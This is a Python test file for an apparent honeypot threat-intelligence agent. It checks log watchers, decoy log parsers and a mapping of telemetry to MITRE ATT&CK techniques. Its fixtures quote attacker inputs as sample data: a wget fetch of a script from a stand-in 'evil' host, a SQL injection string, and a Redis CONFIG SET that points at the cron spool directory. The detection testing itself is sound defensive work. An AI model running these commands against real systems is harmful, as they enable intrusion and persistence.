from agent.cti.ftp_decoy import parse_ftp_line
from agent.cti.mapper import map_telemetry_to_technique
from agent.cti.redis_decoy import parse_redis_line
from agent.cti.watcher import (
    watch_cowrie,
    watch_ftp,
    watch_http,
    watch_redis,
    watch_suricata,
)


def test_multi_source_watchers_exist():
    assert callable(watch_suricata)
    assert callable(watch_cowrie)
    assert callable(watch_http)
    assert callable(watch_ftp)
    assert callable(watch_redis)


def test_parse_ftp_and_redis_lines():
    ftp_line = '{"timestamp": "2026-09-21T05:41:00Z", "src_ip": "172.20.0.5", "source": "ftp-decoy", "event_type": "file_download", "summary": "Attempted exfiltration of decoy file: db-backup-2026.tar.gz"}'
    redis_line = '{"timestamp": "2026-09-21T05:42:00Z", "src_ip": "172.20.0.5", "source": "redis-decoy", "event_type": "exploit_attempt", "summary": "High-risk Redis manipulation: CONFIG SET dir /var/spool/cron"}'

    ftp_ev = parse_ftp_line(ftp_line)
    redis_ev = parse_redis_line(redis_line)

    assert ftp_ev is not None
    assert ftp_ev.source == "ftp-decoy"
    assert redis_ev is not None
    assert redis_ev.source == "redis-decoy"


def test_real_time_telemetry_mitre_mapping():
    ftp_match = map_telemetry_to_technique("ftp-decoy", "file_download", "RETR db-backup-2026.tar.gz")
    ssh_match = map_telemetry_to_technique("cowrie", "command", "Executed command: wget http://evil/x.sh")
    http_match = map_telemetry_to_technique("http-decoy", "exploit_attempt", "POST /login ' OR 1=1--")
    redis_match = map_telemetry_to_technique("redis-decoy", "discovery", "Redis keyspace enumeration: KEYS *")

    assert ftp_match is not None and ftp_match.technique_id == "T1005"
    assert ssh_match is not None and ssh_match.technique_id == "T1105"
    assert http_match is not None and http_match.technique_id == "T1190"
    assert redis_match is not None and redis_match.technique_id == "T1046"
